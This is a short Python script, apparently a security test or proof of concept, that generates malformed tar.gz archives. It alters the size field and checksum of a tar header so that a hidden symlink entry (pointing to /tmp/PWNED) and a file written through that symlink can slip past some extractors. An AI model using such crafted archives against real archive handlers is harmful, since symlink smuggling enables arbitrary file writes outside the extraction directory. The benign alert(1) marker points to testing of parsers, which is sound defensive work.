import sys, os, gzip
sys.argv = ["x", "/dev/null"]
exec(open("craft.py").read().split("ROOT = member")[0].replace("os.makedirs(out, exist_ok=True)",""))
ROOT = member(".", typ=b"5", mode=0o755); IDX = member("./index.html", BODY)
def fix(b):
    b = bytearray(b); b[148:156] = b"        "; b[148:156] = ("%06o\0 " % sum(b)).encode(); return bytes(b)
def setf(h, a, z, val):
    b = bytearray(h); b[a:z] = val.ljust(z-a, b"\0"); return fix(b)
outd = "arch2"; os.makedirs(outd, exist_ok=True)
def w(name, data): open(f"{outd}/{name}.tar.gz","wb").write(gzip.compress(data, mtime=0))
# hidden payload: a symlink header + a file header written through it, placed inside the "data" of x.js
hidden = member("./static", typ=b"2", linkname=b"/tmp/PWNED") + member("./static/pwn.js", b"alert(1)")
for tag, sizefield in (("0o", b"0o%o" % len(hidden)), ("underscore", None), ("plus", b"+%o" % len(hidden)), ("tab", b"\t%o" % len(hidden))):
    if sizefield is None:
        o = "%o" % len(hidden); sizefield = (o[:1] + "_" + o[1:]).encode()
    h = setf(hdr("./x.js", 0), 124, 136, sizefield)
    w("60-size-" + tag, ROOT + IDX + h + hidden + END)
